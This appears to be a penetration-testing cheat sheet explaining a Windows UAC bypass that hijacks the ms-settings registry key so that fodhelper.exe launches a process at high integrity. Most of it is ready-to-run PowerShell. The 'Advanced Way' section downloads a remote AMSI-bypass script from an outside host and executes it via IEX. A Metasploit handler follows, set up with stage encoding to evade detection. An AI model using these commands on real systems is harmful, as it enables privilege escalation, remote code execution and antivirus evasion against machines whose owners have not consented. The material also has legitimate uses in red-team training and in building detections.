# UAC Way to Bypass (Fodhelper.exe)

## Concept

_**Fodhelper**_ binary runs as high integrity

If we create the registry key and add the _**DelegateExecute**_ value, _**Fodhelper**_ will search for the default value (Default) and use the content of the value to create a new process

* If the exploit creates the registry path and sets the (Default) value to an executable (_**powershell.exe**_), it will be spawned as a high integrity process

```powershell
New-Item -Path HKCU:\Software\Classes\ms-settings\shell\open\command -Value powershell.exe –Force

New-ItemProperty -Path HKCU:\Software\Classes\ms-settings\shell\open\command -Name DelegateExecute -PropertyType String -Force

C:\Windows\System32\fodhelper.exe
```

## Advanced Way

```powershell
New-Item -Path HKCU:\Software\Classes\ms-settings\shell\open\command -Value "powershell.exe (New-Object System.Net.WebClient).DownloadString('http://192.168.0.74/run_amsibypass.txt') | IEX" -Force

New-ItemProperty -Path HKCU:\Software\Classes\ms-settings\shell\open\command -Name DelegateExecute -PropertyType String -Force

C:\Windows\System32\fodhelper.exe
```

```bash
msf5 exploit(multi/handler) > set EnableStageEncoding true
EnableStageEncoding => true

msf5 exploit(multi/handler) > set StageEncoder x64/zutto_dekiru
StageEncoder => x64/zutto_dekiru

msf5 exploit(multi/handler) > exploit
```
